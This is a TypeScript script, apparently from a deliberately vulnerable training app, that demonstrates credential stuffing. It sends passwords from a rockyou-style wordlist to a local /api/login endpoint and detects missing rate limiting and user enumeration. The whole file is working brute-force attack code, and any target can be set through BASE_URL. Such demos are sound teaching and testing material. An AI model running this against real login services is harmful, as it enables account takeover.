// Credential stuffing demo. Hammers /api/login with a wordlist.
// Demonstrates VULN #2 (no rate limit) and VULN #6 (user enumeration).
import fs from "node:fs";
import path from "node:path";

const BASE = process.env.BASE_URL ?? "http://localhost:3000";
const target = process.argv[2] ?? "alice";
const wordlist = fs
  .readFileSync(path.join(__dirname, "..", "data", "rockyou-mini.txt"), "utf8")
  .split("\n")
  .map((s) => s.trim())
  .filter(Boolean);

console.log(`[stuff] target=${target} list=${wordlist.length} pw`);

async function main() {
  let attempts = 0;
  const start = Date.now();

  for (const pw of wordlist) {
    attempts++;
    const r = await fetch(`${BASE}/api/login`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ username: target, password: pw }),
    });
    const data: any = await r.json().catch(() => ({}));

    if (r.ok && r.status === 200) {
      const dt = ((Date.now() - start) / 1000).toFixed(2);
      console.log(`\n  HIT after ${attempts} attempts in ${dt}s`);
      console.log(`     ${target} : ${pw}`);
      process.exit(0);
    }
    if (r.status === 429) {
      console.log(`\n[stuff] rate-limited (HTTP 429) after ${attempts} attempts — patch is holding.`);
      process.exit(3);
    }
    if (data.error === "user not found") {
      console.log(`[stuff] user "${target}" doesn't exist (VULN #6 leak).`);
      process.exit(2);
    }
    if (attempts % 10 === 0) process.stdout.write(".");
  }
  console.log("\nno hit.");
  process.exit(1);
}

main();
